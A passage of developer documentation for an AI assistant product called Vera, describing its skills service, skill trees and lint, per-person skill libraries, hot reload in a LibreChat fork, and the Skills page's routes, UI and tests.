source); `undo` of a refresh is still the person's.

**Schedule and status.** The service looks every 15 minutes for sources that are due: not fetched for a day, or failed more than an
hour ago (the first look is at start, so a service that restarts often still fetches them). A fetch that fails (network,
a repository that is gone, a ref that does not exist, a timeout of two minutes) leaves the last copy and the source's status says so. The
status (`state`, `at`, `okAt`, the fetched `commit`, `skills`, `removed`, `skipped` with the reasons, `accepted`, `ignored`, `error`) is not
in the working copy: it is `sources.json` beside the learner's state (`<state>/skills/sources.json`), so it never makes the tree
dirty and a restart keeps it.

## Running it

- **Service**: the `skills` compose service, MCP on
  `127.0.0.1:8323`, bearer token `SKILLS_API_KEY` from `skills.token` (created on first start,
  0600). `GET /status` on the same token feeds `doctor`.
- **State**: repo at `~/.local/share/vera/<tenant>/skills`; learner bookkeeping and its log at
  `~/.local/state/vera/<tenant>/skills/{learner.json,learner.log.jsonl}`.
- **`veractl doctor`** proves a real `list_skills` call (signed as the owner of the host, as the other per-person services are probed), the service running, and (`skills` row) that
  the working copy is clean, every voice's agent document exists and the
  last scope write reached it, and the learner runs; and that every library parses.
- **First deploy**: create the token file, `veractl sync --write` (writes each agent's
  `skills_enabled`/`skills_scope`/`skills`), then `veractl up`. The head image must carry the
  hot reload (`docs/develop/skills.md`).

## The product's own skills

Everything above is one installation's skills of its own. Procedures that any installation needs ship with
the product, in three trees under `skills/` at the root of this repo, each in the layout every reader
already understands (`<tree>/<name>/SKILL.md`, optional flat `references/*.md`):

| Tree | Who reads it | Examples |
| --- | --- | --- |
| `skills/shared` | the head's voices and a person's own machines | `using-long-term-memory`, `publishing-artifacts`, `handing-browser-to-owner`, `deciding-when-to-ask-owner`, `filing-linear-issues`, `fixing-a-tool-not-its-output` |
| `skills/head` | the head's voices only | `how-vera-works`, `answering-from-a-long-pdf`, `filing-dictated-cards`, `planning-a-piece-of-work`, `proposing-transcript-actions`, `reading-a-scan-with-ocr`, `researching-with-an-agent`, `searching-the-company-drive`, `working-in-the-sandbox` |
| `skills/admin` | the head's voices, for the owner and administrators only (`DEPLOYMENT_SKILLS_OWNER_DIRS`) | `administering-vera` |

A skill says which tree it belongs to in its own frontmatter, and may narrow the head's voices:

```yaml
---
name: using-long-term-memory
description: Use when about to recall or retain long-term memory, ...
metadata:
  audience: shared        # equal to the tree it sits in
  voices: [chat]          # optional, head trees only; absent means every voice the tenant lets see them
---
```

The product trees are **neutral**: no person, client, host or path of one installation (the lint refuses
the installation's own names (the owner, a tenant, a brand, a host), a path under a home directory, a machine
path). What is true of one installation lives in its tenant directory (prompts, settings), or in a person's library. The
words are "the owner", "the installation", "the tenant".

### When a tool changes under a skill

A tool's arguments and what it answers change with a release of the product or of the server behind it, and a skill or a prompt that still
describes the old shape costs a voice a failed call each time. `veractl sync` has every server's current tools in hand, so it checks them
against every text a voice reads: the rendered prompt of each voice, the product's skills, the team's, and the library skills given to a
voice (`src/tenant/tool-contracts.mjs`). It names the file, the line and what is wrong:

- a written call (`tool { a, b }`) with an argument the tool does not take, or without one it requires;
- a near miss of a real argument beside the tool's name (`sourceUrls` for `sourceUrl`);
- an argument, a declared result or a whole tool the server had at an earlier sync and has dropped since. `sync --write` keeps what each
  tool had in `<state>/tool-contracts.json`; a server that does not answer loses nothing;
- a result this product changed. No schema says that, so **the change that alters what a tool answers adds a line to `CHANGED_RESULTS`** in
  that file, with the words an old text uses for it.

It only warns: a wrong line in someone's skill is no reason to keep an installation on its last agents. Of a
person's own library it says only how many lines, because a sync's output is read by whoever may read Settings; the list is under `problems` in
`tool-contracts.json`, for the host's operator. A dry run (`sync` without
`--write`) prints the same list.

### One lint

`node src/services/skills/lint-trees.mjs` (run by `pnpm run check`, and by `src/services/skills/lint-trees.test.mjs`
over the committed trees in `pnpm test`) applies the learned-skill gate to every product skill (a `Use when`
trigger, bounded size, no credentials, addresses, em dashes or injection payloads) plus:

- the layout the loaders read: nothing else sits in a tree (a stray file or a group directory is something the
  head ignores without a word);
- frontmatter of `name`, `description` and `metadata` only, `metadata` of `audience` and `voices` only;
- `metadata.audience` equals the tree;
- one name across the trees (a library skill, a Claude Code plugin and omp's custom directories all
  resolve by name);
- a `skill://<name>` link resolves to a skill the same reader loads (a `shared` skill never links a `head` one);
- neutrality, above.

The skills store refuses a write under a name a product tree owns (`reservedNames`), in a library and in the team's skills alike: the
head reads the product's directories first, so such a skill would never be read.

### In the head

Compose bind-mounts the checkout's `skills/` read-only at `/skills-product`, and `librechat.env` lists the
loader's directories in order: `DEPLOYMENT_SKILLS_DIR=/skills-product/shared:/skills-product/head:/skills-product/admin:/skills/team`
(the team's directory last, only with `features.skills`; each person's library is read from `DEPLOYMENT_SKILLS_PEOPLE_DIR=/skills/people`, and the working copy's top level is not
listed: nothing is written there any more). The fork's loader and its 5-second hot reload read
the whole list (`docs/develop/skills.md`, "The deployment-skills hot reload"), so a commit to a product skill in the
checkout `veractl up` ran from reaches the next message with no restart. A name an earlier directory has
wins over a later one.

**The guide.** `how-vera-works` and `administering-vera` answer questions about Vera herself from the pages of `docs/use` and
`docs/administer`. Their `SKILL.md` is a table of the pages and what each is asked as; their `references/` are the pages in both
languages, without pictures or links, written by `src/services/skills/guide.mjs` and never committed: the services image makes them at
build time (an install and an update copy `skills/` out of it), and `veractl render` makes them for a head that mounts a checkout, where an edited page therefore reaches Vera at the next render and not at once.
`administering-vera` sits in `skills/admin`, listed in `DEPLOYMENT_SKILLS_OWNER_DIRS`, so a member's voices never have it: the
table of `how-vera-works` says to send them to their administrator.

**Who gets which skills.** The product skills (`shared`, `head`) name no person and are how Vera behaves, and the
team's skills are written for everyone, so every person's voice gets them; the `skills` section only opens the skills page. A person's own
skills (their library) are resolved for that person alone, whatever their role: another person's are absent from the skills a voice lists,
`read_skill` by name finds nothing, and `/api/skills` hides them. The check is made where the head resolves a run's skills, from the signed-in
person (`docs/administer/multi-user.md`).

Which voice sees a product skill is the same structural scope as a library skill's, computed from the same helper
(`src/tenant/skill-trees.mjs`, `headSkillScopes`) and written by `veractl sync --write` and by the skills
service every five minutes into each agent's `skills` allowlist, and within a second of a sync rewriting `agents.json`, so a voice the
sync just created is scoped before the `doctor` that follows it. The tenant's `skillTrees` block sets it:

```yaml
skillTrees:
  head: true          # mount shared + head into the head (default true)
  voices: [chat]      # voices that see the product's skills at all (omitted: every voice; []: none)
```

A skill with no `metadata.voices` goes to every voice in `skillTrees.voices` (omit the key for every voice of the tenant; an empty list means none, so the mount stays but no catalog shows a product skill; use `head: false` to remove the mount); one that names voices goes to
those of them. `head: false` removes the mount, the env line and the allowlist entries.

### Memory-use rules: one text, layered

`skills/shared/using-long-term-memory` is the only text of the rules for using long-term memory: the two archives and which one you are in,
when to recall, what triggers a retain, what is worth storing, the lesson form, no credentials, the
memory-or-skill-or-repo-file table. The surfaces layer on it:

- **The head**: for a voice that mounts a memory server, `render-prompt.mjs` puts the skill's body in the prompt
  (recall and retain have to be habits from the first turn, not something to look up) and then a
  `## This installation` heading, under which the tenant's own `prompts/memory.md` has what is specific to it:
  the trigger words in its language, the wording of its confirmations. A voice with no memory
  tools gets neither.

**`reflect` and `reflect_now` are different things.** `reflect` is the memory tool (Hindsight): it synthesises one
answer across many stored memories. `reflect_now` is the skills tool in the head: it has the skill learner
reflect on the current conversation and decide whether a procedure is worth keeping. One reads and answers from
memory; the other writes skills and touches no memory.

## Traps

- **A bad skill file does not break the head, it freezes it.** A duplicate name or an invalid
  frontmatter makes the loader throw, and the hot reload then keeps the previous catalog and logs a
  warning until the directory changes again. The service only writes files the lint passed, so this
  is a hand-edit hazard; `docker logs vera-librechat | grep deploymentSkills` shows it.
- **Layout is exactly `<dir>/<name>/SKILL.md`.** `<dir>/<group>/<name>/SKILL.md` is silently
  ignored by the loader, and `SKILL.md` is case-sensitive.
- **Scope lives in `metadata.voices`, not beside `name`.** An unrecognised top-level key loads with
  a warning on every reload; `metadata` is a recognised key and loads clean.
- **The agents PATCH route is not used to move a skill's scope.** It snapshots the whole agent
  (hundreds of tool entries) per call; the service sets the one field directly. `sync-agents`
  writes the same list from the same helper, so the two agree.
- **`disable-model-invocation` and `always-apply` are never written.** A skill cannot force itself
  into every turn, and the frontmatter has no `allowed-tools`: a skill cannot grant a tool.

## Loading and showing skills in the head

A skill is a directory with a `SKILL.md`. The head reads the product's skills, the team's, each person's own library and the learned ones, hot-reloads them when files change, and shows everything that reaches the signed-in person on the Skills page. This part is the head's side, with the lines an upstream merge must keep.

### The deployment-skills hot reload

LibreChat loads "deployment skills" (a directory of `<name>/SKILL.md`, `DEPLOYMENT_SKILLS_DIR`) once
at startup. The self-learning loop (`docs/develop/skills.md`) rewrites that directory all day, and a
restart of the api would cut live conversations, so the fork carries
`packages/api/src/skills/deploymentWatch.ts`: with `DEPLOYMENT_SKILLS_WATCH_INTERVAL_MS` set
(minimum 1000; the tenant env renders 5000 with `features.skills`) it polls a signature of the
tree and, only on a change, re-runs the loader and swaps the registry in one assignment. Unset,
nothing changes: no timer, no different version numbers.

`DEPLOYMENT_SKILLS_DIR` takes several directories joined by the path delimiter (`:`), read in order:
the product's own skill trees (`/skills-product/shared`, `/skills-product/vera`) come first, then the team's skills
(`/skills/team`, a directory of the learned working copy that an administrator writes from Settings), the installation's
learned skills (`/skills`) last, because they have different writers and different git histories and must not be
merged on disk. The watcher's signature covers every directory. A duplicate name inside one directory still fails
the load; a name an earlier directory already has is skipped with a warning in the later one, so a learned skill can
never freeze the catalog or shadow a product skill (`docs/develop/skills.md`, "The product's own skills").
`DEPLOYMENT_SKILLS_OWNER_DIRS` (a subset of that list) marks the skills of those directories
`sourceMetadata.ownerOnly`: `mergeDeploymentSkillIds(ids, { includeOwnerOnly })` leaves them out for a person who is not the owner
or an administrator on a multi-user head (`canUseLearnedSkills` in `tenantAccess.js`), so the list, the skill tool and the agent's
allowlist cannot reach them, and `canAccessSkillResource` and the agent-management routes answer not found for their ids.
The render no longer sets `DEPLOYMENT_SKILLS_OWNER_DIRS` (a person's learned skills are their library's), so on a rendered head no directory is owner-only; the loader and these checks stay for a head that sets it by hand.
`/skills/team` is not in that list, so every person resolves the team's skills. `DEPLOYMENT_SKILLS_OPTIONAL_DIRS` (also a subset, `/skills/team`) names directories that may be absent: one that is missing is skipped instead of failing the load, since a fresh installation has no team directory yet and git removes it with its last skill. **Personal skills**: with several users
the database skills of the head's own skills feature are their author's alone, by one helper (`api/server/services/Skills/personal.js`:
`ownSkillIds`, which narrows what the ACL gives a person to the skills they wrote, and `withOwnSkillIds`) used at every place a
run's skills are resolved (`withDeploymentSkillIds` in `skillDeps.js` for the chat, responses and OpenAI-compatible runs, the
agent list's viewer scope, the skill states, the `/api/skills` list, whose public list and tenant-wide manager listing are off) and
`ownsPersonalSkill` where a skill is read by id (`canAccessSkillResource`, the agent-management routes in `management.ts`);
`markPersonalSkillIds` in `packages/api/src/agents/skills.ts` lets `resolveAgentScopedSkillIds` add the person's own skills to a
voice's `selected` allowlist, and `/api/config`'s `personalSkills` (the tenant layer is on) lets the `$` picker offer them on such an agent too
(`filterSkillsForPopover`'s `isOwn`, `SkillsCommand.tsx`); `skills.create` is `requireSkillCreate` on the routes that write one and `canCreateSkill` for the agent's
authoring tool, and sharing one (`PUT /api/permissions/skill/*`) is refused. The Settings
area's Skills area reaches the skills service through `api/server/routes/tenantTeamSkills.js` (mounted at `/api/tenant/team-skills`,
404 unless `TENANT_SKILLS_URL` and `SKILLS_API_KEY` are set, audience `skills`, a table of routes like the Settings proxy;
`/api/config` carries `teamSkillsEnabled`).
**The skills area (all `TENANT-ONLY`)**: the proxy also forwards `GET /catalog` (`history`, `undo` and `catalog` are names the service
refuses for a skill, so none shadows a `/<name>` route). The deployment loader records `sourceMetadata.root`, the last segment of the
directory a skill came from (`shared`, `head`, `team`, `skills`), so the skills page can tell the origin of a row without a second
request (`classifySkill` in `client/src/components/TenantSettings/skills/origin.ts`: not deployment is personal, `ownerOnly` is learned,
`root: team` is the team's, a product tree otherwise). The skills page's rows, filters and detail read it further than the Settings area
does (below, "The Skills page: everything that reaches the person"). `createSkill` and `updateSkill` of the skills routes, the handlers and the agent's
authoring tool are wrapped by `refuseDeploymentName` and `refuseDeploymentRename` (`services/Skills/personal.js`): a personal skill may
not take the name of a product or team skill, refused as a validation issue `NAME_TAKEN`.
On an upstream merge keep those three wraps and the `root` line in `loadDeploymentSkillsFromDirectories`.

Two behaviours to know. A reload that throws (a duplicate name, a half-written file) keeps the
previous registry and logs a warning until the directory changes again. And while the watcher is
on, a deployment skill's `version` is a hash of its content instead of the constant 1, because
the code-sandbox upload cache and the prime dedupe are keyed by id plus version: without it a
changed skill would keep serving its old bundled files. Upstream has no equivalent.

### Each person's library in the head

The head reads each person's library (`docs/develop/skills.md`, "Each person's library") for that person only. `DEPLOYMENT_SKILLS_PEOPLE_DIR`
(`/skills/people` with `features.skills`; not part of `DEPLOYMENT_SKILLS_DIR`) is read by the same loader:
`<dir>/<person key>/skills/<name>/SKILL.md` becomes a skill seeded `deployment-skill:person:<key>:<name>` (its files too, so two people's
skills of one name never share an id), with `sourceMetadata.person`, `.voices` and `.agents` from its `metadata`. The registry indexes
names to a list, so those skills coexist and `getByName` picks the one in the caller's accessible ids. `ids` and
`mergeDeploymentSkillIds` take a `personKey` (`userKeyOf(req.user)` in `skillDeps.js`, the skill states and their pruning) and include
only that person's skills; with none, no library skill. A person's skill named like a product, team or learned skill is skipped for that
person with a warning naming the key, and a malformed one is skipped with a warning too, so neither can freeze the shared catalog. The hot
reload's signature covers the people directory (`computePeopleSkillsSignature`).

A library skill reaches a voice only when its `metadata.voices` names it: `TENANT_VOICE_AGENTS` (`{ "<agent id>": "<voice id>" }`, rendered
from the agent sync's `agents.json`, so it is empty until the first sync has run and a render follows) tells `resolveAgentScopedSkillIds`
which voice an agent is. It drops the person's library skills that name another voice from every branch (scope all included) and adds
the ones that name this voice after the allowlist, the way `markPersonalSkillIds` adds personal skills; a subagent is resolved with its
own agent id. An agent that is no voice gets none.

The renderer wraps BLOCK 1's body and BLOCK 2's body in `<!-- vera:rules -->` and `<!-- vera:profile -->` marker lines
(`src/render/render-prompt.mjs`, kept apart by `prompt-dewrap.mjs`). `fillPersonRules` (`packages/api/src/agents/personRules.ts`), run in
`initializeAgent` before `replaceSpecialVars`, swaps in the signed-in person's `rules/rules.md` then `rules/writing.md`, and
`rules/profile.md`, from the people directory when they are not empty (cached by mtime and size), and strips the markers and the blank
run they leave either way: a person with no files reads the text a tenant read before the markers.

The head's own skills page writes a person's OWN skills through the skills service's `/v1/library/` routes in tenant mode.
`api/server/services/Skills/library.js` is the client (`TENANT_SKILLS_URL`, `SKILLS_API_KEY`, the signed identity of `req.user` for the
audience `skills`; `enabled()` also needs `DEPLOYMENT_SKILLS_PEOPLE_DIR`, so a head without the library keeps writing the database) and
`libraryPage.js` is the middleware `routes/skills.js` puts in front of the page's database handlers (`list`, `create`, `importSkill`,
`get`, `patch`, `remove`; each calls `next()` when the library is off). A create or import writes with
`audience { voices: every voice of TENANT_VOICE_AGENTS, agents: false }` and `origin: 'authored'`; an update leaves the audience out. A `.md`
import is the skill, a zip or `.skill` is its SKILL.md plus `references/*.md`, and anything else in it is refused with a sentence. After a
write the answer carries the skill and the registry is reloaded once (`checkDeploymentSkillsNow` in `deploymentWatch.ts`), so the list does
not wait for the watch's next tick. The page tells the client a library skill is the person's own (`author` is the person; the client's
`classifySkill` reads `sourceMetadata.person` as personal). `ownSkillIds` (`Skills/personal.js`) reads no database skill of a person while
the library is wired. The GitHub skill sync is off with the tenant layer (`Skills/sync.js`, the admin
`/sync` routes). A merge of upstream must keep: the `libraryPage.*` handlers in the routes of `routes/skills.js`, the `tenantActive()`
guards in `sync.js` and `routes/admin/skills.js`, the early return in `ownSkillIds`, the `export` of `serializeSkill` (`handlers.ts`),
`personSkillId` (`deployment.ts`) and `checkDeploymentSkillsNow` (`deploymentWatch.ts`), and the person branch of `classifySkill`.

### The Skills page: everything that reaches the person

The head's Skills page lists everything that reaches the signed-in person (the product's skills, the team's, their own, their agents', the ones learned from chats, external ones), says where each comes from and where it arrives, and holds the always-on rules and the agents' proposals as a pinned entry at the top (`docs/develop/skills.md`, "Each person's library"). Everything below is `TENANT-ONLY`, under `client/src/components/Skills/library/` and `api/server/routes/tenantLibrary.js`.

- **The routes** (`routes/tenantLibrary.js`, mounted at `/api/tenant/library`, behind `requireJwtAuth` and `requireSection('skills')`, `Cache-Control:
  no-store`, 404 unless `library.enabled()`): a call of the skills service's `/v1/library/` API through the library client
  (`services/Skills/library.js`, whose `request(user, method, path, body)` is the one door), signed for `req.user` (audience `skills`). The
  person is the session's: no query, body or header names another, no header of the caller is forwarded (the machine headers are the
  machine relay's alone), and every part of a request is checked against its own shape and rebuilt before it is sent (a body carries
  only the fields the service takes). `GET /skills` (the library's list with each skill's `audience`, `origin` and dates, `canWrite`, and
  `voices`, the tenant's voice ids), `POST /skills/:name/audience` (`{ voices?, agents?, machines?, why? }`, `machines: null` is every
  machine), `GET /history[?name&machine&file&limit]` (`file`: `rules/<file>.md` or `machines/<id>/notes.md`), `POST /undo` (`{ commit, why? }`), `GET /rules` and `PUT /rules/:file` (`profile.md`,
  `rules.md`, `writing.md`), `GET|PUT /machines/:id/notes`, `GET /proposals[?state=open|approved|refused]` and `POST /proposals/:id`
  (`{ decision: approve|refuse, why? }`). There is no route to make a proposal (only an agent does, or the memory cleanup when a memory contradicts a rule: its `by` reads "cleanup:<person>", the card says "by the memory cleanup", and the reason names the memory and the rule with the date of each) and none for the sources. The service
  answers `{ ok: false, code, message, problems }`, which passes through with its status; the service's own 401 (the head's bearer
  refused) is a 502, as in the library client. An audience change and an undo reload the head's skills registry at once
  (`checkDeploymentSkillsNow`), so the next list has it.
- **The list.** The page's own list (the database handlers, `libraryPage.list`) is joined by name, for the skills whose `sourceMetadata.person` is set, with
  `GET /skills` of the library (`library/useSkillRows.ts`, one query shared by every row, the detail and the rules), and every page of it is read. The origin is
  `originOf` in `library/model.ts` (the library's `origin` for the person's skills, `classifySkill` for the others); the destination filter (Everywhere,
  Voices, Coding tools and, with two or more computers, each connected one, from `GET /api/machines`, a disconnected one left out: `reaches`, the options in `library/destinations.ts`; one select, `library/DestinationSelect.tsx`, on the page and in the sidebar) works over the loaded rows.
  A product skill's reach is its tree's (`readersOf`), the team's is every voice. Nothing is said by name until the voices' names and the machines are read
  (`Directory.ready`), so no id shows where a name will.
- **The sidebar panel** (`sidebar/SkillsSidePanel.tsx`, `lists/SkillListItem.tsx`): a search, one destination select, then captioned sections that are always
  open: "Sempre attive" / "Always on" with the rules entry, and one per origin (yours, from your coding tools, learned, the team's, the product's, external) with its
  count and one-line rows. The captions and the rules entry are drawn on the first frame; counts and rows fill in, the rows only once the library has said
  where they come from. Without the library (`GET /skills` is 404) there is no rules entry and the origin is read from the loader's marks.
- **The rules entry** (`sidebar/RulesEntry.tsx`, `library/PinnedRules.tsx`): a link to `/skills/rules` saying what the texts hold, their size against the limit
  (`GET /rules`) and, on the same line, the badge of open proposals (`GET /proposals?state=open`). The page's own row above its table is the same component.
  `/skills/rules` is its own route in `routes/index.tsx`, ahead of `skills/:skillId`, and `SkillsView` shows `library/RulesView.tsx` in the main pane for it.
- **A skill's detail** (`display/SkillDetail.tsx`, `library/SkillReach.tsx`): under the name, one line (`library/Provenance.tsx`): the
  origin, who wrote it and who last changed it, read from `GET /history?name=<skill>&limit=100` (the actor trailer: `person:`, `agent:<key>/<machine>/<agent>`, `run:`,
  `learner:<key>/<voice>`, `team:`). A history shorter than 100 is the whole of it, so its oldest `create` is the writer; a longer one
  only says who changed it last. An external skill says its source and when it was refreshed; a product or team skill says so. "Arriva a"
  (`library/AudienceBox.tsx`) is the audience itself for a skill of the person's library, written through the audience route one
  change at a time and shown at once (taken back when the service refuses, with its words): a checkbox per voice the person may use, a checkbox for the agents on the person's machines, and, with them on,
  every machine or only some (radio, then a checkbox per machine; taking the last machine away is every machine again; none is written until one is ticked).
  The audience of an external skill is editable too, its text is not (`SkillDetail` hides Edit and Delete for it). A product or team skill, or a role
  without `skills.create`, shows the same facts as words. "Storia" (`library/HistoryList.tsx`) lists the skill's commits (what, who, why,
  when) with "Annulla" on each, which posts `/undo` for that commit (the service refuses one that touched more than the library, or does
  not apply cleanly, and the page shows its sentence).
- **The rules view** (`library/RulesView.tsx`): the always-on size against its limit (`GET /rules`: `tokens`, `limit`) as words and a meter,
  then tabs: Proposals (with the count), Who you are (`profile.md`), Rules (`rules.md`), How to write (`writing.md`) and one per connected
  machine (its notes). It opens on the proposals when some wait and on the rules otherwise, and keeps the tab once it has landed; the tab is
  `?tab=` in the address. A proposal card (`ProposalCard.tsx`) says who proposed it and when, which text, the reason in the agent's words and a line diff of
  before and after (`lineDiff`, a longest common subsequence by line), with "Applica" and "Rifiuta"; a tool fix the learner opened (`kind: 'tool'`, `ToolFixCard`) shows instead the file, the patch a run made by hand and the change to make, with "L'ho cambiato" and "Scarta", which only record the answer; the service applies a yes in the same commit
  only if the text it replaces is still in the file exactly once, and the card shows its refusal when it is not. Each file tab (`TextEditor.tsx`) shows
  the text formatted, with an Edit button that opens the editor, its Save (a rules file's `PUT /rules/<file>`, a machine's `PUT /machines/<id>/notes`) and its history (`GET /history?file=<target>&limit=10`: the commits that touched
  that file, an approved proposal's among them, which the service finds by path and names with a `Target` trailer). A role without `skills.create` reads and decides nothing.
- **When the skills service does not answer** (`useLibraryState`: `off` is a 404, the library is not on here and the page is what it was; `unreachable` is any other error;
  the library is asked again every 30 s until it answers): nothing the service knows is shown and nothing is made up in its place. The list shows one notice with Try again, no
  origin sections and no reach words, the destination select is disabled, one plain list is in the order the head gave, and the rules entry stays with "Non raggiungibile" in
  place of a count; a skill's detail shows the notice instead of the line, "Arriva a" and "Storia"; the rules view says the service could not be reached.
- **Undo** reads the library again and then the head's own skill queries (the list, the skill by id, its files); when the undo took the skill away (it undid its creation) those
  queries are forgotten and the page leaves for `/skills`. `SkillBoxes` is keyed by the skill, so an error or a half-made machine choice never shows on the next skill.
  With the boxes the skill's text has no scroller of its own (the page scrolls): a nested scroller was one a keyboard could not reach on a phone.
- **Tests**: `routes/__tests__/tenantLibrary.spec.js` (identity from the session only, no caller header forwarded, every route's
  shape and what it rebuilds, the refusals as the service said them), and, against mocked routes (`client/test/skillsLibrary.ts`),
  `sidebar/__tests__/SkillsSidePanel.spec.tsx` (the sections, the destination select and the rules entry), `library/__tests__/SkillReach.spec.tsx` (the
  audience writes, the history and the undo), `RulesView.spec.tsx` (tabs, apply and refuse, a rules save, a machine's notes) and `model.spec.ts`.
  A merge of upstream must keep the `rows` of `SkillList`, the sections and the rules entry of `SkillsSidePanel`,
  the `skills/rules` route and its branch in `SkillsView`, and the three additions to `SkillDetail` (the line, the boxes, and Edit and Delete hidden for an external skill).
